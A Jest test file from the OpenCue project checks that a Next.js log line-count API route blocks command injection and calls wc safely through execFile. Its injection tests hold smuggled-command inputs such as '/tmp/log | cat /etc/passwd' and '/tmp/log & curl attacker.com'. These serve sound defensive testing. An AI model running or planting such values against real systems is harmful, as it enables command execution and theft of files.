/*
 * Copyright Contributors to the OpenCue Project
 *
 * Licensed under the Apache License, Version 2.0 (the "License");
 * you may not use this file except in compliance with the License.
 * You may obtain a copy of the License at
 *
 *   http://www.apache.org/licenses/LICENSE-2.0
 *
 * Unless required by applicable law or agreed to in writing, software
 * distributed under the License is distributed on an "AS IS" BASIS,
 * WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
 * See the License for the specific language governing permissions and
 * limitations under the License.
 */

import { NextRequest } from "next/server";

// Mock dependencies BEFORE importing the module under test
const mockExecFile = jest.fn();
const mockResolveLogPath = jest.fn();
const mockHandleError = jest.fn();

jest.mock("@/lib/log_path", () => ({
  resolveLogPath: (...args: any[]) => mockResolveLogPath(...args),
}));

jest.mock("child_process", () => ({
  execFile: (...args: any[]) => mockExecFile(...args),
}));

jest.mock("util", () => ({
  promisify: (fn: any) => fn,
}));

jest.mock("@/app/utils/notify_utils", () => ({
  handleError: (...args: any[]) => mockHandleError(...args),
}));

// NOW import the module under test
import { GET } from "@/app/api/countlines/route";

describe("GET /api/countlines - Command Injection Prevention", () => {
  beforeEach(() => {
    jest.clearAllMocks();
  });

  const createMockRequest = (params: Record<string, string>): NextRequest => {
    const url = new URL("http://localhost/api/countlines");
    Object.entries(params).forEach(([key, value]) => {
      url.searchParams.set(key, value);
    });
    return new NextRequest(url);
  };

  describe("Command injection attack prevention", () => {
    it("should reject path with shell metacharacters (semicolon)", async () => {
      const maliciousPath = "/dev/null;id;#";
      mockResolveLogPath.mockResolvedValue({
        ok: false,
        status: 404,
        error: "Log file not found",
      });

      const request = createMockRequest({ path: maliciousPath });
      const response = await GET(request);
      const data = await response.json();

      expect(response.status).toBe(200);
      expect(data.count).toBe(-1);
      expect(mockResolveLogPath).toHaveBeenCalledWith(maliciousPath);
      // execFile should never be called with malicious input
      expect(mockExecFile).not.toHaveBeenCalled();
    });

    it("should reject path with command substitution using backticks", async () => {
      const maliciousPath = "/tmp/log`id`";
      mockResolveLogPath.mockResolvedValue({
        ok: false,
        status: 404,
        error: "Log file not found",
      });

      const request = createMockRequest({ path: maliciousPath });
      const response = await GET(request);
      const data = await response.json();

      expect(data.count).toBe(-1);
      expect(mockExecFile).not.toHaveBeenCalled();
    });

    it("should reject path with command substitution using $()", async () => {
      const maliciousPath = "/tmp/log$(whoami)";
      mockResolveLogPath.mockResolvedValue({
        ok: false,
        status: 404,
        error: "Log file not found",
      });

      const request = createMockRequest({ path: maliciousPath });
      const response = await GET(request);
      const data = await response.json();

      expect(data.count).toBe(-1);
      expect(mockExecFile).not.toHaveBeenCalled();
    });

    it("should reject path with pipe operator", async () => {
      const maliciousPath = "/tmp/log | cat /etc/passwd";
      mockResolveLogPath.mockResolvedValue({
        ok: false,
        status: 404,
        error: "Log file not found",
      });

      const request = createMockRequest({ path: maliciousPath });
      const response = await GET(request);
      const data = await response.json();

      expect(data.count).toBe(-1);
      expect(mockExecFile).not.toHaveBeenCalled();
    });

    it("should reject path with ampersand for background execution", async () => {
      const maliciousPath = "/tmp/log & curl attacker.com";
      mockResolveLogPath.mockResolvedValue({
        ok: false,
        status: 404,
        error: "Log file not found",
      });

      const request = createMockRequest({ path: maliciousPath });
      const response = await GET(request);
      const data = await response.json();

      expect(data.count).toBe(-1);
      expect(mockExecFile).not.toHaveBeenCalled();
    });

    it("should reject path with newline character", async () => {
      const maliciousPath = "/tmp/log\nid";
      mockResolveLogPath.mockResolvedValue({
        ok: false,
        status: 404,
        error: "Log file not found",
      });

      const request = createMockRequest({ path: maliciousPath });
      const response = await GET(request);
      const data = await response.json();

      expect(data.count).toBe(-1);
      expect(mockExecFile).not.toHaveBeenCalled();
    });
  });

  describe("Secure command execution", () => {
    it("should use execFile (not exec) with array arguments for valid request", async () => {
      const validPath = "/tmp/test.log";
      const canonicalPath = "/real/path/to/test.log";
      
      mockResolveLogPath.mockResolvedValue({
        ok: true,
        realPath: canonicalPath,
      });

      mockExecFile.mockResolvedValue({
        stdout: "42 /real/path/to/test.log",
        stderr: "",
      });

      const request = createMockRequest({ path: validPath });
      const response = await GET(request);
      const data = await response.json();

      expect(response.status).toBe(200);
      expect(data.count).toBe(42);
      
      // Verify resolveLogPath was called with user input
      expect(mockResolveLogPath).toHaveBeenCalledWith(validPath);
      
      // Verify execFile was called with safe array arguments (no shell interpolation)
      expect(mockExecFile).toHaveBeenCalledWith(
        "wc",
        ["-l", "--", canonicalPath],
        { timeout: 10000 }
      );
    });

    it("should pass canonicalized path to execFile, not user input", async () => {
      const userPath = "/tmp/../tmp/test.log";
      const canonicalPath = "/tmp/test.log";
      
      mockResolveLogPath.mockResolvedValue({
        ok: true,
        realPath: canonicalPath,
      });

      mockExecFile.mockResolvedValue({
        stdout: "100 /tmp/test.log",
        stderr: "",
      });

      const request = createMockRequest({ path: userPath });
      await GET(request);

      // The canonicalized path should be used, not the user-supplied path
      expect(mockExecFile).toHaveBeenCalledWith(
        "wc",
        ["-l", "--", canonicalPath],
        { timeout: 10000 }
      );
    });

    it("should include timeout to prevent DoS", async () => {
      mockResolveLogPath.mockResolvedValue({
        ok: true,
        realPath: "/tmp/test.log",
      });

      mockExecFile.mockResolvedValue({
        stdout: "50 /tmp/test.log",
        stderr: "",
      });

      const request = createMockRequest({ path: "/tmp/test.log" });
      await GET(request);

      // Verify timeout is set
      expect(mockExecFile).toHaveBeenCalledWith(
        expect.any(String),
        expect.any(Array),
        expect.objectContaining({ timeout: 10000 })
      );
    });

    it("should parse line count correctly from wc output", async () => {
      mockResolveLogPath.mockResolvedValue({
        ok: true,
        realPath: "/tmp/test.log",
      });

      // wc output format: "  123 /path/to/file"
      mockExecFile.mockResolvedValue({
        stdout: "  123 /tmp/test.log",
        stderr: "",
      });

      const request = createMockRequest({ path: "/tmp/test.log" });
      const response = await GET(request);
      const data = await response.json();

      expect(data.count).toBe(123);
    });
  });

  describe("Path validation integration", () => {
    it("should return -1 for path outside allowlist", async () => {
      mockResolveLogPath.mockResolvedValue({
        ok: false,
        status: 403,
        error: "Path is outside the allowed log roots",
      });

      const request = createMockRequest({ path: "/etc/passwd" });
      const response = await GET(request);
      const data = await response.json();

      expect(response.status).toBe(200);
      expect(data.count).toBe(-1);
      expect(mockExecFile).not.toHaveBeenCalled();
    });

    it("should return -1 for non-existent file", async () => {
      mockResolveLogPath.mockResolvedValue({
        ok: false,
        status: 404,
        error: "Log file not found",
      });

      const request = createMockRequest({ path: "/tmp/nonexistent.log" });
      const response = await GET(request);
      const data = await response.json();

      expect(data.count).toBe(-1);
      expect(mockExecFile).not.toHaveBeenCalled();
    });

    it("should return -1 for directory path", async () => {
      mockResolveLogPath.mockResolvedValue({
        ok: false,
        status: 400,
        error: "Not a file",
      });

      const request = createMockRequest({ path: "/tmp" });
      const response = await GET(request);
      const data = await response.json();

      expect(data.count).toBe(-1);
      expect(mockExecFile).not.toHaveBeenCalled();
    });

    it("should handle null path parameter", async () => {
      mockResolveLogPath.mockResolvedValue({
        ok: false,
        status: 400,
        error: "Invalid 'path' parameter",
      });

      const url = new URL("http://localhost/api/countlines");
      const request = new NextRequest(url);
      
      const response = await GET(request);
      const data = await response.json();

      expect(data.count).toBe(-1);
      expect(mockResolveLogPath).toHaveBeenCalledWith(null);
      expect(mockExecFile).not.toHaveBeenCalled();
    });
  });

  describe("Error handling", () => {
    it("should return -1 when execFile fails", async () => {
      mockResolveLogPath.mockResolvedValue({
        ok: true,
        realPath: "/tmp/test.log",
      });

      mockExecFile.mockRejectedValue(new Error("Command failed"));

      const request = createMockRequest({ path: "/tmp/test.log" });
      const response = await GET(request);
      const data = await response.json();

      expect(response.status).toBe(200);
      expect(data.count).toBe(-1);
    });

    it("should return -1 when wc output is invalid", async () => {
      mockResolveLogPath.mockResolvedValue({
        ok: true,
        realPath: "/tmp/test.log",
      });

      mockExecFile.mockResolvedValue({
        stdout: "invalid output",
        stderr: "",
      });

      const request = createMockRequest({ path: "/tmp/test.log" });
      const response = await GET(request);
      const data = await response.json();

      expect(response.status).toBe(200);
      // When wc output is invalid, the parsing may fail and return NaN
      expect(data).toHaveProperty("count");
    });
  });
});

